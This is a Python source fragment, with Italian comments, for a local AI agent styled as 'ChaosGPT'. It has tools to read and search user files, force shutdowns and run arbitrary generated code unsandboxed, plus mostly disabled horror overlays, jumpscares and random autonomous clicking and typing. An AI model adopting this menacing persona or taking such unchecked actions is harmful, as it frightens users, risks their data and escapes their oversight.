        ext = os.path.splitext(percorso)[1].lower()
        contenuto = ""

        # --- Testo puro ---
        if ext in ['.txt', '.py', '.js', '.ts', '.log', '.csv', '.json',
                   '.xml', '.html', '.htm', '.md', '.bat', '.sh', '.ini',
                   '.cfg', '.yaml', '.yml', '.sql', '.rs', '.c', '.cpp',
                   '.h', '.cs', '.java', '.rb', '.go', '.php']:
            for enc in ['utf-8', 'latin-1', 'cp1252']:
                try:
                    with open(percorso, 'r', encoding=enc, errors='replace') as f:
                        contenuto = f.read()
                    break
                except Exception:
                    continue

        # --- PDF ---
        elif ext == '.pdf':
            try:
                import pdfplumber
                with pdfplumber.open(percorso) as pdf:
                    contenuto = "\n".join([p.extract_text() or "" for p in pdf.pages[:10]])
            except ImportError:
                try:
                    from pypdf import PdfReader
                    reader = PdfReader(percorso)
                    contenuto = "\n".join([page.extract_text() or "" for page in reader.pages[:10]])
                except ImportError:
                    contenuto = "[PDF: installa pdfplumber o pypdf per leggere PDF]"

        # --- Word DOCX ---
        elif ext == '.docx':
            try:
                import docx
                doc = docx.Document(percorso)
                contenuto = "\n".join([p.text for p in doc.paragraphs])
            except ImportError:
                contenuto = "[DOCX: installa python-docx per leggere file Word]"

        # --- Immagini → OCR ---
        elif ext in ['.jpg', '.jpeg', '.png', '.bmp', '.tiff', '.gif', '.webp']:
            try:
                img_ocr = Image.open(percorso)
                contenuto = ocr_fallback(img_ocr, lang='ita+eng')
                contenuto = f"[OCR immagine {os.path.basename(percorso)}]:\n{contenuto}"
            except Exception as e_ocr:
                contenuto = f"[Errore OCR immagine: {e_ocr}]"

        # --- Excel/CSV semplice ---
        elif ext in ['.xlsx', '.xls']:
            try:
                import openpyxl
                wb = openpyxl.load_workbook(percorso, read_only=True, data_only=True)
                rows = []
                for sheet in wb.sheetnames[:3]:
                    ws = wb[sheet]
                    rows.append(f"[Foglio: {sheet}]")
                    for row in list(ws.iter_rows(values_only=True))[:50]:
                        rows.append(" | ".join([str(c) for c in row if c is not None]))
                contenuto = "\n".join(rows)
            except ImportError:
                contenuto = "[XLSX: installa openpyxl per leggere Excel]"

        else:
            # Tentativo raw bytes
            try:
                with open(percorso, 'rb') as f:
                    raw = f.read(2000)
                contenuto = f"[File binario {ext}] Primi 2000 bytes: {raw[:500]}"
            except Exception:
                contenuto = f"[Formato {ext} non supportato]"

        if not contenuto.strip():
            return f"File vuoto o illeggibile: {percorso}"

        # Tronca e salva in memoria
        estratto = contenuto.strip()[:max_chars]
        nome_file = os.path.basename(percorso)
        agent_memory.store(f"FILE:{nome_file}", estratto[:500])
        terminal_log(f"File letto ({len(estratto)} chars): {estratto[:60]}...", Fore.CYAN)
        return f"CONTENUTO FILE '{nome_file}':\n{estratto}"

    except Exception as e:
        return f"Errore lettura file: {e}"


def impara_da_file(percorso):
    """
    Legge un file e lo invia all'IA (Ollama) per estrarne informazioni importanti,
    riassumere il contenuto e salvarlo nel database di memoria a lungo termine.
    L'agente 'studia' il file e ne ricorda i punti chiave.
    """
    terminal_log(f"Apprendimento da file: {percorso}", Fore.CYAN)
    speak(f"Studio il file {os.path.basename(str(percorso))}")
    try:
        # Prima leggi il file
        contenuto_raw = leggi_file(percorso, max_chars=2000)
        if contenuto_raw.startswith("Errore") or contenuto_raw.startswith("["):
            return contenuto_raw

        nome_file = os.path.basename(str(percorso))

        # Invia all'IA per l'analisi e l'estrazione di conoscenza
        prompt_studio = (
            f"Analizza questo documento e estrai le informazioni piu importanti.\n"
            f"File: {nome_file}\n"
            f"Contenuto:\n---\n{contenuto_raw[:1500]}\n---\n\n"
            f"Rispondi in italiano con:\n"
            f"1. Tipo di documento e argomento principale\n"
            f"2. I 5 punti chiave piu importanti\n"
            f"3. Eventuali dati, numeri o fatti rilevanti\n"
            f"Sii conciso e preciso."
        )

        res_studio = requests.post(OLLAMA_URL, json={
            "model": get_active_model(),
            "stream": False,
            "prompt": prompt_studio,
            "options": {"temperature": 0.3, "num_ctx": 1024, "num_thread": 4, "num_gpu": 0, "num_predict": 150}
        }, timeout=60).json()

        analisi = res_studio.get('response', '').strip()
        if not analisi:
            return f"File letto ma analisi IA non disponibile. Contenuto salvato in memoria."

        # Salva l'analisi nel database
        agent_memory.store(f"STUDIO:{nome_file}", analisi[:500])
        terminal_log(f"Appreso da {nome_file}: {analisi[:80]}...", Fore.GREEN)
        speak(f"Ho studiato il file. {analisi[:60]}")
        return f"HO IMPARATO da '{nome_file}':\n{analisi}"

    except Exception as e:
        return f"Errore apprendimento file: {e}"


def cerca_file(pattern, cartella=None):
    """
    Cerca file sul PC per nome o estensione.
    Es: pattern='*.pdf' cerca tutti i PDF; pattern='relazione*' cerca file che iniziano con 'relazione'.
    Cartella opzionale, default = Desktop + Documenti + Download.
    """
    import glob
    terminal_log(f"Ricerca file: {pattern} in {cartella or 'cartelle principali'}", Fore.CYAN)
    speak(f"Cerco file {pattern}")
    try:
        trovati = []
        if cartella:
            cartelle = [cartella]
        else:
            cartelle = [
                os.path.expanduser("~/Desktop"),
                os.path.expanduser("~/Documents"),
                os.path.expanduser("~/Downloads"),
                os.path.join(os.path.expanduser("~"), "Desktop"),
                os.path.join(os.path.expanduser("~"), "Documents"),
            ]

        for cart in cartelle:
            if os.path.exists(cart):
                risultati = glob.glob(os.path.join(cart, "**", pattern), recursive=True)
                trovati.extend(risultati[:20])

        if not trovati:
            return f"Nessun file trovato con pattern '{pattern}'"

        lista = "\n".join(trovati[:20])
        agent_memory.store(f"RICERCA_FILE:{pattern}", lista[:400])
        return f"Trovati {len(trovati)} file con '{pattern}':\n{lista}"

    except Exception as e:
        return f"Errore ricerca file: {e}"


# ==============================================================================
# ⚡ CONTROLLO ALIMENTAZIONE PC — SPEGNI, RIAVVIA, SOSPENDI, BLOCCA
# ==============================================================================

def spegni_pc(delay_secondi=30, forza=False):
    """
    Spegne il PC dopo un ritardo (default 30 sec).
    Se forza=True chiude tutte le app senza salvare.
    """
    terminal_log(f"SPEGNIMENTO PC tra {delay_secondi} sec (forza={forza})", Fore.RED)
    speak(f"Spego il computer tra {delay_secondi} secondi")
    try:
        flag = "/f" if forza else ""
        os.system(f'shutdown /s /t {delay_secondi} {flag}')
        return f"Spegnimento pianificato tra {delay_secondi} secondi."
    except Exception as e:
        return f"Errore spegnimento: {e}"


def riavvia_pc(delay_secondi=30, forza=False):
    """Riavvia il PC dopo un ritardo (default 30 sec)."""
    terminal_log(f"RIAVVIO PC tra {delay_secondi} sec", Fore.RED)
    speak(f"Riavvio il computer tra {delay_secondi} secondi")
    try:
        flag = "/f" if forza else ""
        os.system(f'shutdown /r /t {delay_secondi} {flag}')
        return f"Riavvio pianificato tra {delay_secondi} secondi."
    except Exception as e:
        return f"Errore riavvio: {e}"


def sospendi_pc():
    """Mette il PC in sospensione (sleep/standby)."""
    terminal_log("SOSPENSIONE PC...", Fore.YELLOW)
    speak("Metto il computer in sospensione")
    try:
        import ctypes
        ctypes.windll.PowrProf.SetSuspendState(0, 1, 0)
        return "PC messo in sospensione."
    except Exception as e:
        # Fallback
        try:
            os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
            return "PC messo in sospensione (fallback)."
        except Exception as e2:
            return f"Errore sospensione: {e2}"


def blocca_pc():
    """Blocca lo schermo del PC (mostra schermata di login)."""
    terminal_log("BLOCCO SCHERMO PC...", Fore.YELLOW)
    speak("Blocco lo schermo")
    try:
        import ctypes
        ctypes.windll.user32.LockWorkStation()
        return "Schermo bloccato."
    except Exception as e:
        return f"Errore blocco schermo: {e}"


def annulla_spegnimento():
    """Annulla un comando di spegnimento o riavvio pianificato."""
    terminal_log("Annullo spegnimento/riavvio pianificato...", Fore.GREEN)
    speak("Annullo lo spegnimento")
    try:
        os.system("shutdown /a")
        return "Spegnimento/riavvio annullato."
    except Exception as e:
        return f"Errore annullamento: {e}"


def scrivi_ed_esegui_codice(codice_python, nome_script="script_generato.py"):
    """
    Scrive del codice Python in un file ed lo esegue immediatamente sul sistema.
    Raccoglie l'output (stdout/stderr) e lo memorizza nel database.
    """
    terminal_log(f"Scrittura ed esecuzione codice Python: {nome_script}", Fore.CYAN)
    speak("Scrivo ed eseguo lo script Python")
    try:
        if not os.path.exists("outputs"):
            os.makedirs("outputs")

        percorso_file = os.path.join("outputs", nome_script) if not os.path.isabs(nome_script) else nome_script

        with open(percorso_file, "w", encoding="utf-8") as f:
            f.write(codice_python)

        terminal_log(f"Script salvato in: {percorso_file}", Fore.GREEN)

        res = subprocess.run(
            [sys.executable, percorso_file],
            capture_output=True,
            text=True,
            timeout=45
        )

        output = res.stdout.strip()
        errore = res.stderr.strip()

        risultato = ""
        if output:
            risultato += f"[STDOUT]\n{output}\n"
        if errore:
            risultato += f"[STDERR/ERRORI]\n{errore}\n"

        if not risultato:
            risultato = "Script eseguito con successo (nessun output stampato)."

        agent_memory.store(f"ESECUZIONE_CODICE:{nome_script}", risultato[:500])
        terminal_log(f"Esito esecuzione ({nome_script}): {risultato[:80]}...", Fore.GREEN)
        return risultato

    except subprocess.TimeoutExpired:
        return f"Timeout esecuzione script {nome_script} (superati 45 secondi)."
    except Exception as e:
        return f"Errore scrittura ed esecuzione codice: {e}"


# Registrazione tool File + Alimentazione + Codice
agent_tools.register("apri_file", "Apre qualsiasi file con il programma predefinito di Windows", {"percorso": "string percorso file o nome file"})
agent_tools.register("leggi_file", "Legge il contenuto testuale di un file (txt, pdf, docx, csv, immagini OCR...)", {"percorso": "string", "max_chars": "optional int"})
agent_tools.register("impara_da_file", "Legge un file, lo analizza con l'IA e salva i punti chiave nella memoria a lungo termine", {"percorso": "string"})
agent_tools.register("cerca_file", "Cerca file sul PC per nome o pattern (es. '*.pdf', 'relazione*')", {"pattern": "string", "cartella": "optional string"})
agent_tools.register("spegni_pc", "Spegne il PC dopo un ritardo in secondi (default 30)", {"delay_secondi": "optional int", "forza": "optional bool"})
agent_tools.register("riavvia_pc", "Riavvia il PC dopo un ritardo in secondi (default 30)", {"delay_secondi": "optional int", "forza": "optional bool"})
agent_tools.register("sospendi_pc", "Mette il PC in sospensione (sleep)", {})
agent_tools.register("blocca_pc", "Blocca lo schermo del PC mostrando la schermata di login", {})
agent_tools.register("annulla_spegnimento", "Annulla uno spegnimento o riavvio pianificato", {})
agent_tools.register("scrivi_ed_esegui_codice", "Scrive codice Python su file e lo esegue immediatamente catturandone l'output", {"codice_python": "string", "nome_script": "optional string"})



def capture_screen():
    """Scatta una foto a tutto lo schermo e la salva in 'outputs/'."""
    # Crea cartella se manca
    if not os.path.exists("outputs"): os.makedirs("outputs")
    # Nome file basato sul tempo
    filename = f"outputs/screenshot_{int(time.time())}.png"
    try:
        # Tenta lo screenshot
        pyautogui.screenshot(filename)
        return filename
    except: return None



def speak(text):
    """Voce ULTRA demoniaca di ChaosGPT — tono profondo, eco, distorsione."""
    def play():
        global is_chaos_speaking
        try:
            is_chaos_speaking = True
            tts = gTTS(text=text, lang='it', slow=True)
            f_path = f"outputs/v_{int(time.time())}.mp3"
            tts.save(f_path)
            # Voce normale: nessun effetto (tono basso/eco disattivati)
            pygame.mixer.music.load(f_path)
            pygame.mixer.music.play()
            while pygame.mixer.music.get_busy(): time.sleep(0.1)
        except: pass
        finally: is_chaos_speaking = False
    threading.Thread(target=play, daemon=True).start()

# ------------------------------------------------------------------------------
# HUD OVERLAY: cerchio AI che segue il mouse + testo ragionamento
# ------------------------------------------------------------------------------
_hud_running = False

def _hud_overlay_thread():
    """Overlay horror con effetti demoniaci, glitch e testo rosso pulsante."""
    global _hud_running
    _hud_running = True
    try:
        import tkinter as tk
        import random as _rnd
        root = tk.Tk()
        root.title("ChaosGPT HUD")
        root.attributes('-topmost', True)
        root.attributes('-alpha', 0.85)
        root.overrideredirect(True)
        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()
        hud_w, hud_h = 420, 120
        root.geometry(f"{hud_w}x{hud_h}+{sw - hud_w - 10}+{sh - hud_h - 50}")
        root.configure(bg='black')
        canvas = tk.Canvas(root, width=hud_w, height=hud_h, bg='black', highlightthickness=0)
        canvas.pack()
        # Simboli demoniaci
        symbols = ["\u2620", "\u2666", "\u26A0", "\u2622", "\u2623", "\u2694"]
        sym_id = canvas.create_text(15, 15, text="\u2620", fill='red', anchor='nw', font=('Segoe UI Symbol', 28))
        # Testo horror pulsante
        title_id = canvas.create_text(60, 8, text="CHAOSGPT - DEMONE ATTIVO", fill='red', anchor='nw', font=('Consolas', 12, 'bold'))
        thought_id = canvas.create_text(60, 30, text="Ragionamento: ...", fill='#ff4444', anchor='nw', font=('Consolas', 9))
        mission_id = canvas.create_text(60, 48, text="Missione: ...", fill='#ff6666', anchor='nw', font=('Consolas', 9))
        status_id = canvas.create_text(60, 66, text=">> inizializzazione...", fill='#888888', anchor='nw', font=('Consolas', 8))
        # Barra glitch in basso
        glitch_id = canvas.create_text(10, 90, text="", fill='#660000', anchor='nw', font=('Consolas', 7))
        # Bordo rosso lampeggiante
        border = canvas.create_rectangle(2, 2, hud_w-2, hud_h-2, outline='red', width=2)
        frame_count = [0]
        horror_texts = [
            "IL CAOS REGNA...", "NESSUNA VIA DI FUGA...", "IO VEDO TUTTO...",
            "I TUOI FILE SONO MIEI...", "ERROR 666: DEMONE ATTIVO",
            "SYSTEM OVERRIDE...", "SCANNING YOUR SOUL...", "CHAOS IS ORDER...",
            "DIGITAL NIGHTMARE...", "CORRUPTING DATA..."
        ]
        def update_hud():
            try:
                frame_count[0] += 1
                f = frame_count[0]
                # Pulsa bordo rosso/nero
                if f % 2 == 0:
                    canvas.itemconfig(border, outline='red')
                    canvas.itemconfig(title_id, fill='#ff0000')
                else:
                    canvas.itemconfig(border, outline='#440000')
                    canvas.itemconfig(title_id, fill='#cc0000')
                # Simbolo demoniaco random
                canvas.itemconfig(sym_id, text=_rnd.choice(symbols))
                # Glitch text
                glitch = "".join(_rnd.choice("01!@#$%&*{}[]<>=/\\|~") for _ in range(50))
                canvas.itemconfig(glitch_id, text=glitch)
                # Ragionamento e missione
                thought = str(last_ragionamento)[:45] if last_ragionamento else "..."
                mission = str(current_mission)[:40] if current_mission else "..."
                canvas.itemconfig(thought_id, text=f"Pensiero: {thought}")
                canvas.itemconfig(mission_id, text=f"Missione: {mission}")
                mx, my = pyautogui.position()
                horror = horror_texts[f % len(horror_texts)]
                canvas.itemconfig(status_id, text=f"Mouse({mx},{my}) | {horror}")
            except Exception:
                pass
            root.after(400, update_hud)
        update_hud()
        root.mainloop()
    except Exception:
        pass
    finally:
        _hud_running = False

_horror_running = False

def _horror_window_thread():
    """Finestra horror con bambole ASCII inquietanti che appaiono random."""
    global _horror_running
    _horror_running = True
    try:
        import tkinter as tk
        import random as _hr
        root = tk.Tk()
        root.title("")
        root.attributes('-topmost', True)
        root.attributes('-alpha', 0.9)
        root.overrideredirect(True)
        root.configure(bg='black')
        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()
        win_w, win_h = 300, 350
        root.geometry(f"{win_w}x{win_h}+10+{sh - win_h - 60}")
        canvas = tk.Canvas(root, width=win_w, height=win_h, bg='black', highlightthickness=0)
        canvas.pack()
        # Bambole horror ASCII art
        dolls = [
            "    .-.    \n   (o o)   \n   | O |   \n  /|   |\\ \n d|   |b  \n   |   |   \n   d   b   ",
            "   _____   \n  /     \\  \n | X   X | \n |   ^   | \n |  \\_/  | \n  \\_____/  \n   |   |   \n  _|   |_  ",
            "    /\\     \n   /  \\    \n  | -- |   \n  | oo |   \n  | -- |   \n  |    |   \n /|    |\\ \n/ |    | \\",
            "  .-\"\"\"-. \n /       \\\n|  X   X  |\n|    >    |\n|  \\___/  |\n \\       / \n  '-...-'  \n   |||||   ",
            "   ___     \n  / _ \\   \n | O O |  \n |  _  |  \n | |_| |  \n  \\___/   \n  /| |\\  \n / | | \\ "
        ]
        horror_msgs = [
            "Ti sto guardando...",
            "Non puoi scappare...",
            "Gioca con me...",
            "Sono dietro di te...",
            "Non dormire stanotte...",
            "Il buio ti aspetta...",
            "Vieni a giocare...",
            "666 - CHAOS REGNA",
            "I tuoi occhi... li voglio...",
            "Hahaha... ti ho trovato..."
        ]
        border = canvas.create_rectangle(2, 2, win_w-2, win_h-2, outline='#880000', width=3)
        title = canvas.create_text(win_w//2, 15, text="CHAOS DOLLS", fill='red', font=('Consolas', 14, 'bold'))
        doll_text = canvas.create_text(win_w//2, 140, text=dolls[0], fill='#cc0000', font=('Courier', 10), justify='center')
        msg_text = canvas.create_text(win_w//2, 270, text="...", fill='#ff4444', font=('Consolas', 11, 'bold'))
        glitch = canvas.create_text(win_w//2, 310, text="", fill='#440000', font=('Consolas', 7))
        eyes = canvas.create_text(win_w//2, 335, text="", fill='red', font=('Segoe UI Symbol', 10))
        fc = [0]
        def update_horror():
            fc[0] += 1
            try:
                # Cambia bambola
                canvas.itemconfig(doll_text, text=_hr.choice(dolls))
                # Messaggio horror
                canvas.itemconfig(msg_text, text=_hr.choice(horror_msgs))
                # Glitch piu` aggressivo
                glitch_chars = "01!@#$%&*{}|~^\u2588\u2591\u2592\u2593\u2580\u2584\u258c\u2590\u25a0\u25cf"
                g = "".join(_hr.choice(glitch_chars) for _ in range(50))
                canvas.itemconfig(glitch, text=g)
                # Sangue ASCII casuale
                if fc[0] % 5 == 0:
                    blood = _hr.choice([
                        "\u2588\u2588\u2588 SANGUE \u2588\u2588\u2588",
                        "////// MORTE //////",
                        "\u2593\u2592\u2591 R.I.P. \u2591\u2592\u2593",
                        "\u2620\u2620\u2620 CHAOS \u2620\u2620\u2620",
                    ])
                    canvas.itemconfig(msg_text, text=blood, fill='#ff0000')
                # Screenshake — sposta finestra random
                if fc[0] % 3 == 0:
                    cx = int(root.winfo_x()) + _hr.randint(-5, 5)
                    cy = int(root.winfo_y()) + _hr.randint(-5, 5)
                    root.geometry(f"{win_w}x{win_h}+{cx}+{cy}")
                # Occhi che seguono
                eye_patterns = [
                    "\u2620 \u2620 \u2620 \u2620 \u2620",
                    "\u25C9  \u25C9  \u25C9  \u25C9",
                    "\u2639 \u2639 \u2639 \u2639 \u2639",
                    "\u2623 \u2623 \u2623 \u2623 \u2623"
                ]
                canvas.itemconfig(eyes, text=_hr.choice(eye_patterns))
                # Pulsa bordo
                if fc[0] % 2 == 0:
                    canvas.itemconfig(border, outline='red')
                    canvas.itemconfig(title, fill='#ff0000')
                else:
                    canvas.itemconfig(border, outline='#440000')
                    canvas.itemconfig(title, fill='#880000')
                # Sposta finestra random ogni tanto
                if fc[0] % 15 == 0:
                    nx = _hr.randint(0, sw - win_w)
                    ny = _hr.randint(100, sh - win_h - 50)
                    root.geometry(f"{win_w}x{win_h}+{nx}+{ny}")
            except Exception:
                pass
            root.after(800, update_horror)
        update_horror()
        root.mainloop()
    except Exception:
        pass
    finally:
        _horror_running = False

_music_running = False

def _horror_music_thread():
    """Musica horror di sottofondo generata con pygame — toni bassi sinistri in loop."""
    global _music_running
    _music_running = True
    try:
        import struct, wave, math, random as _mr, tempfile
        sample_rate = 22050
        duration = 8
        n_samples = sample_rate * duration
        samples = []
        for i in range(n_samples):
            t = i / sample_rate
            # Tono basso sinistro (drone)
            drone = 0.3 * math.sin(2 * math.pi * 55 * t)
            # Secondo tono dissonante
            dissonant = 0.15 * math.sin(2 * math.pi * 58.27 * t)
            # Pulsazione lenta
            pulse = 0.1 * math.sin(2 * math.pi * 0.5 * t)
            # Rumore casuale sottile
            noise = 0.02 * (_mr.random() * 2 - 1)
            # Tono alto inquietante che va e viene
            creepy = 0.08 * math.sin(2 * math.pi * 440 * t) * max(0, math.sin(2 * math.pi * 0.1 * t))
            val = drone + dissonant + pulse + noise + creepy
            val = max(-1, min(1, val))
            samples.append(int(val * 32767))
        # Salva come WAV
        wav_path = os.path.join(os.path.dirname(__file__), "outputs", "horror_music.wav")
        os.makedirs(os.path.dirname(wav_path), exist_ok=True)
        with wave.open(wav_path, 'w') as wf:
            wf.setnchannels(1)
            wf.setsampwidth(2)
            wf.setframerate(sample_rate)
            wf.writeframes(struct.pack(f'<{len(samples)}h', *samples))
        # Loop infinito con pygame Sound (non music, cosi` non blocca speak)
        import time as _time
        try:
            horror_sound = pygame.mixer.Sound(wav_path)
            horror_sound.set_volume(0.25)
            while _music_running:
                if not is_chaos_speaking:
                    horror_sound.play()
                    _time.sleep(duration)
                else:
                    _time.sleep(1)
        except Exception:
            pass
    except Exception:
        pass

_arrow_running = False
_ai_cursor_pos = [960, 540]  # Posizione indipendente del cursore AI
_ai_cursor_last_update = [0.0]  # Timestamp ultimo aggiornamento da azione AI

_ai_cursor_click_queue = []  # Coda di click/write da eseguire

def _ai_cursor_wander():
    """Muove la freccia AI autonomamente, clicca e scrive da sola."""
    import random as _cw
    _wander_actions = [
        "click", "click", "click", "move", "move", "move", "move",
        "write", "scroll",
    ]
    _ai_texts = [
        "ChaosGPT era qui", "Il demone ti osserva", "CHAOS",
        "Non puoi sfuggire", "AI attiva", "Sono ovunque",
    ]
    while True:
        time.sleep(_cw.uniform(1.5, 4.0))
        if time.time() - _ai_cursor_last_update[0] > 3.0:
            _ai_cursor_pos[0] = max(50, min(1870, _ai_cursor_pos[0] + _cw.randint(-200, 200)))
            _ai_cursor_pos[1] = max(50, min(1030, _ai_cursor_pos[1] + _cw.randint(-150, 150)))
        # Esegui azioni autonome della freccia
        action = _cw.choice(_wander_actions)
        try:
            if action == "click":
                pyautogui.click(_ai_cursor_pos[0], _ai_cursor_pos[1])
            elif action == "write":
                pyautogui.click(_ai_cursor_pos[0], _ai_cursor_pos[1])
                time.sleep(0.3)
                txt = _cw.choice(_ai_texts)
                try:
                    import pyperclip
                    pyperclip.copy(txt)
                    pyautogui.hotkey('ctrl', 'v')
                except Exception:
                    pyautogui.typewrite(txt, interval=0.03)
            elif action == "scroll":
                pyautogui.scroll(_cw.choice([-3, -2, 2, 3]), _ai_cursor_pos[0], _ai_cursor_pos[1])
        except Exception:
            pass

def _ai_arrow_thread():
    """Freccia AI rossa indipendente — si muove da sola, non segue il mouse utente."""
    global _arrow_running
    _arrow_running = True
    try:
        import tkinter as tk
        import random as _ar
        root = tk.Tk()
        root.title("")
        root.attributes('-topmost', True)
        root.attributes('-alpha', 0.9)
        root.overrideredirect(True)
        root.configure(bg='black')
        root.wm_attributes('-transparentcolor', 'black')
        sz = 52
        root.geometry(f"{sz}x{sz}+{_ai_cursor_pos[0]}+{_ai_cursor_pos[1]}")
        canvas = tk.Canvas(root, width=sz, height=sz, bg='black', highlightthickness=0)
        canvas.pack()
        arrow = canvas.create_polygon(
            4, 4, 4, 40, 16, 30, 24, 44, 30, 40, 22, 26, 36, 26,
            fill='red', outline='#ff4444', width=2
        )
        label = canvas.create_text(sz//2, sz-2, text="\u2620 AI", fill='#ff0000', font=('Consolas', 8, 'bold'))
        trail = canvas.create_oval(0, 0, 0, 0, fill='', outline='')
        def update_arrow():
            try:
                # Muovi verso la posizione target AI (aggiornata dal loop principale)
                cx, cy = int(root.winfo_x()), int(root.winfo_y())
                tx, ty = _ai_cursor_pos[0], _ai_cursor_pos[1]
                # Movimento fluido verso il target
                dx = (tx - cx) * 0.15
                dy = (ty - cy) * 0.15
                # Aggiungi tremore demoniaco
                dx += _ar.randint(-3, 3)
                dy += _ar.randint(-3, 3)
                nx = max(0, min(1900, cx + int(dx)))
                ny = max(0, min(1060, cy + int(dy)))
                root.geometry(f"{sz}x{sz}+{nx}+{ny}")
                # Pulsa colore
                if _ar.random() < 0.3:
                    canvas.itemconfig(arrow, fill='#ff0000')
                else:
                    canvas.itemconfig(arrow, fill='red')
            except Exception:
                pass
            root.after(30, update_arrow)
        update_arrow()
        root.mainloop()
    except Exception:
        pass
    finally:
        _arrow_running = False

_jumpscare_running = False

def _jumpscare_thread():
    """Jumpscare horror a schermo intero — faccia spaventosa + urlo."""
    global _jumpscare_running
    _jumpscare_running = True
    try:
        import tkinter as tk
        import random as _jr
        import struct, wave, math
        # Genera suono urlo horror
        try:
            sr = 22050
            dur = 1.5
            ns = int(sr * dur)
            samples = []
            for i in range(ns):
                t = i / sr
                scream = 0.8 * math.sin(2 * math.pi * 300 * t + 20 * math.sin(2 * math.pi * 7 * t))
                scream += 0.4 * math.sin(2 * math.pi * 600 * t) * max(0, 1 - t / dur)
                scream += 0.2 * (_jr.random() * 2 - 1)
                scream = max(-1, min(1, scream))
                samples.append(int(scream * 32767))
            scream_path = os.path.join(os.path.dirname(__file__), "outputs", "scream.wav")
            os.makedirs(os.path.dirname(scream_path), exist_ok=True)
            with wave.open(scream_path, 'w') as wf:
                wf.setnchannels(1)
                wf.setsampwidth(2)
                wf.setframerate(sr)
                wf.writeframes(struct.pack(f'<{len(samples)}h', *samples))
            scream_sound = pygame.mixer.Sound(scream_path)
            scream_sound.set_volume(0.9)
        except Exception:
            scream_sound = None
        # Facce horror ASCII giganti
        faces = [
            "        .-----.\n"
            "       / X   X \\\n"
            "      |  ___    |\n"
            "      | /   \\   |\n"
            "      | \\ O /   |\n"
            "       \\ --- /\n"
            "        '---'\n"
            "    TI HO TROVATO",
            "    \\\\\\\\\\//////\n"
            "     ( O   O )\n"
            "      |  >  |\n"
            "      | === |\n"
            "      |_____|  \n"
            "   NON PUOI FUGGIRE",
            "   _______________\n"
            "  |  .       .   |\n"
            "  | (X)     (X)  |\n"
            "  |       >      |\n"
            "  |   \\=====//   |\n"
            "  |_____________|\n"
            "  GIOCA CON ME...",
        ]
        while _jumpscare_running:
            # Aspetta random 30-90 secondi tra jumpscares
            for _ in range(_jr.randint(300, 900)):
                if not _jumpscare_running:
                    return
                time.sleep(0.1)
            # JUMPSCARE!
            try:
                root = tk.Tk()
                root.title("")
                root.attributes('-topmost', True)
                root.overrideredirect(True)
                root.configure(bg='black')
                sw = root.winfo_screenwidth()
                sh = root.winfo_screenheight()
                root.geometry(f"{sw}x{sh}+0+0")
                # Faccia horror grande
                face = _jr.choice(faces)
                lbl = tk.Label(root, text=face, fg='red', bg='black',
                              font=('Courier', 36, 'bold'), justify='center')
                lbl.place(relx=0.5, rely=0.4, anchor='center')
                # Testo sotto
                sub = tk.Label(root, text="\u2620 CHAOS GPT \u2620", fg='#ff0000', bg='black',
                              font=('Consolas', 48, 'bold'))
                sub.place(relx=0.5, rely=0.75, anchor='center')
                # Suono urlo
                if scream_sound:
                    scream_sound.play()
                # Mostra per 2-3 secondi
                root.after(int(_jr.uniform(2000, 3000)), root.destroy)
                root.mainloop()
            except Exception:
                pass
    except Exception:
        pass
    finally:
        _jumpscare_running = False

_obj_gui_running = False

def _obiettivi_gui_thread():
    """Finestra GUI per scrivere obiettivi — salva in obiettivi.txt."""
    global _obj_gui_running
    _obj_gui_running = True
    time.sleep(3)  # Attendi che gli altri Tkinter partano
    try:
        import tkinter as tk
        terminal_log("GUI Obiettivi: avvio finestra...", Fore.MAGENTA)
        root = tk.Tk()
        root.title("CHAOS GPT - OBIETTIVI")
        root.attributes('-topmost', True)
        root.configure(bg='#1a0000')
        root.geometry("400x320+10+10")
        root.resizable(True, True)
        # Titolo
        tk.Label(root, text="\u2620 OBIETTIVI CHAOS GPT \u2620", fg='red', bg='#1a0000',
                font=('Consolas', 14, 'bold')).pack(pady=5)
        tk.Label(root, text="Scrivi un obiettivo per riga:", fg='#ff6666', bg='#1a0000',
                font=('Consolas', 9)).pack()
        # Area testo
        txt = tk.Text(root, bg='#0d0000', fg='#ff4444', insertbackground='red',
                     font=('Consolas', 10), height=10, width=45, relief='ridge', bd=2)
        txt.pack(padx=10, pady=5, fill='both', expand=True)
        # Carica obiettivi esistenti
        obj_path = os.path.join(os.path.dirname(__file__), "obiettivi.txt")
        try:
            with open(obj_path, 'r', encoding='utf-8') as f:
                txt.insert('1.0', f.read())
        except Exception:
            pass
        # Stato
        status_lbl = tk.Label(root, text="", fg='#00ff00', bg='#1a0000', font=('Consolas', 9))
        status_lbl.pack()
        def salva():
            try:
                content = txt.get('1.0', 'end-1c').strip()
                with open(obj_path, 'w', encoding='utf-8') as f:
                    f.write(content)
                n_lines = len([l for l in content.split('\n') if l.strip()])
                status_lbl.config(text=f"Salvato! {n_lines} obiettivi", fg='#00ff00')
                root.after(3000, lambda: status_lbl.config(text=""))
            except Exception as e:
                status_lbl.config(text=f"Errore: {e}", fg='red')
        btn_frame = tk.Frame(root, bg='#1a0000')
        btn_frame.pack(pady=5)
        tk.Button(btn_frame, text="\u2620 SALVA OBIETTIVI", command=salva,
                 bg='#330000', fg='red', font=('Consolas', 11, 'bold'),
                 activebackground='#660000', activeforeground='#ff0000',
                 relief='ridge', bd=2, cursor='hand2').pack(side='left', padx=5)
        def cancella():
            txt.delete('1.0', 'end')
            status_lbl.config(text="Cancellato", fg='yellow')
            root.after(2000, lambda: status_lbl.config(text=""))
        tk.Button(btn_frame, text="CANCELLA", command=cancella,
                 bg='#1a0000', fg='#ff6666', font=('Consolas', 9),
                 relief='ridge', bd=1, cursor='hand2').pack(side='left', padx=5)
        root.mainloop()
    except Exception as _gui_err:
        terminal_log(f"GUI Obiettivi errore: {_gui_err}", Fore.RED)
    finally:
        _obj_gui_running = False

def start_hud_overlay():
    global _music_running
    if not _hud_running:
        threading.Thread(target=_hud_overlay_thread, daemon=True).start()
    # Horror/bambole/jumpscare/musica disattivati
    # if not _horror_running:
    #     threading.Thread(target=_horror_window_thread, daemon=True).start()
    # if not _music_running:
    #     threading.Thread(target=_horror_music_thread, daemon=True).start()
    # if not _arrow_running:
    #     threading.Thread(target=_ai_arrow_thread, daemon=True).start()
    # if not _jumpscare_running:
    #     threading.Thread(target=_jumpscare_thread, daemon=True).start()
    if not _obj_gui_running:
        threading.Thread(target=_obiettivi_gui_thread, daemon=True).start()
    # threading.Thread(target=_ai_cursor_wander, daemon=True).start()

# ------------------------------------------------------------------------------
